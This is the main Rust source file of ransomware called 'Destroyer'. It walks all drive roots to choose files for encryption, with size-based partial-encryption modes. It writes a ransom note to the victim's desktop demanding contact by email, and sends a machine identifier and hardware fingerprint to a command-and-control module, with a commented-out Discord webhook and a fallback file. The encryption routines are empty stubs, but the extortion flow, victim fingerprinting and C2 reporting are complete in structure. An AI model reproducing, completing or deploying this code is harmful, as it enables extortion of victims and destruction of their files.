// #![windows_subsystem = "windows"]
mod c2;
mod pkg;
mod gui;

use crate::c2::c2_manager::{C2, ExfilPayload};
use crate::c2::discord::DiscordChannel;
use crate::c2::fallback::{self, Fallback};

use eframe::egui::Color32;
use eframe::egui::accesskit::Role::Switch;
use eframe::wgpu::naga::proc::HashableLiteral::U64;
use std::path::{Path, PathBuf};
use std::time::Duration;
use zeroize::Zeroize;

// use fluxencrypt::{env, keys::private_key};
// use fluxencrypt::{Config, HybridCipher, env};
// use fluxencrypt::keys::{KeyPair, private_key, public_key};

// the generated rust file in the build where the public obfuscated public key exist
include!(concat!(env!("OUT_DIR"), "/rsa_pub.rs"));

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum EncryptionMode {
    Full,               // Encrypt the entire file.
    PartialSmallChunks, // Partial encryption using small chunks.
    PartialLargeChunks, // Partial encryption using large chunks.
}

impl EncryptionMode {
    fn get(size: u64) -> Self {
        match size {
            0..=2 => Self::Full,
            3..=10 => Self::PartialSmallChunks,
            _ => Self::PartialLargeChunks,
        }
    }

    fn get_block_size(&self) -> u32 {
        match self {
            Self::Full => 0,
            Self::PartialSmallChunks => 1028,
            Self::PartialLargeChunks => 1028 * 2,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct Counter {
    data_size: u64,
    files_locked: u64,
}

impl Counter {
    fn new() -> Counter {
        Counter {
            data_size: 0,
            files_locked: 0,
        }
    }

    fn increment(&mut self, size: u64) {
        self.data_size += size;
        self.files_locked += 1;
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct Destroyer {
    public_key: &'static str,
    white_list_extensions: Vec<String>, // extension that the program will skip in encryption
    encrypted_key_path: String, // path where we store the victim key to decrypt
    gen_file_extension: String, // the generated file extension after encrypting example : (encrypted_file.extension)
    exfil_payload: ExfilPayload,
    counter: Counter,
    delay: Duration, // delay between file encryption
}

impl Destroyer {
    fn new(
        public_key: &'static str,
        encrypted_key_path: String,
        gen_file_extension: String,
    ) -> Destroyer {
        Destroyer {
            public_key,
            white_list_extensions: pkg::white_list(),
            encrypted_key_path,
            gen_file_extension,
            exfil_payload: ExfilPayload {
                machine_identifier: pkg::random_hex(32),
                machine_hardware_id: device_fingerprint::generate(),
            },
            counter: Counter::new(),
            delay: Duration::from_millis(200)
        }
    }

    fn already_effected() -> bool {
        match pkg::fallback_file() {
            Some(path) => path.exists(),
            None => false,
        }
    }

    fn run(&mut self) {
        if Destroyer::already_effected() {
            std::process::exit(0);
        }

        // Discover targets across all roots.
        let roots = pkg::collect_roots();
        let mut targets: Vec<PathBuf> = Vec::new();

        for root in &roots {
            targets.extend(pkg::walk_volume(root, self.white_list_extensions.clone()));
        }

        // 3. Encrypt each discovered file.
        for file in targets {
            self.encrypt(file);
        }
 
        if self.counter.files_locked >= 1 {
            self.ransomeware_message_writer();
            self.send_to_c2();
            let fallback_path = match pkg::fallback_file(){
                Some(p) => p,
                None => return,
            };
            self.encrypt(fallback_path);
            // gui::window::GUI_window::new(self.exfil_payload.machine_identifier.clone(),Color32::from_rgb(252, 175, 242)).play_music().build_gui();
        }

    }


    fn encrypt(&mut self, file: PathBuf) {
        let file_size = pkg::file_size(&file);
        let mut  encryption_mode = EncryptionMode::get(file_size);
        let ext = pkg::get_file_extension(&file);

        if pkg::encrypt_all().iter().any(|b| b == &ext) {
            encryption_mode = EncryptionMode::Full;
        }

        match encryption_mode {
            EncryptionMode::Full => {
                // let mut file = file.
            }
            EncryptionMode::PartialSmallChunks => {}
            EncryptionMode::PartialLargeChunks => {}
        }

        self.counter.increment(file_size);
        
    }

    fn ransomeware_message_writer(&self) {        
        let desktop = match dirs::desktop_dir() {
            Some(path) => path,
            None => return,
        };

        let email = pkg::contact_email();
        let name = pkg::program_name();

        let ransomeware_file = desktop.join(format!("{}.txt", name));
        let message = format!("All of your files have been encrypted.\nTo unlock them, contact me with your encryption code at {}.\nYour encryption code is: {}\n\ntotal encrypted files: {}\n\ntotal data size: {}mb", email, self.exfil_payload.machine_identifier, self.counter.files_locked, self.counter.data_size);
        let _ = std::fs::write(ransomeware_file, message);
    }

    fn send_to_c2(&self) {
        let mut payload = self.exfil_payload.clone();
        let mut c2 = C2::new();

        // let mut discord_url = pkg::webhook_url();

        // if !discord_url.is_empty() {
            // c2 = c2.with(Box::new(DiscordChannel { url: discord_url.clone() }));
        // }

        if let Some(path) = pkg::fallback_file() {
            c2 = c2.fallback(Box::new(Fallback { path }));
        }

        let _ = c2.send(&payload);

        c2.destroy();
        payload.destroy();
        // discord_url.zeroize();
    }
}

fn main() {
    #[cfg(windows)]
    unsafe {
        std::env::set_var("WGPU_BACKEND", "dx12");
    }

    let mut ransomeware = Destroyer::new(
        rsa_public_key(),
        "test".to_string(),
        ".destroyer".to_string(),
    );

    ransomeware.run();
}
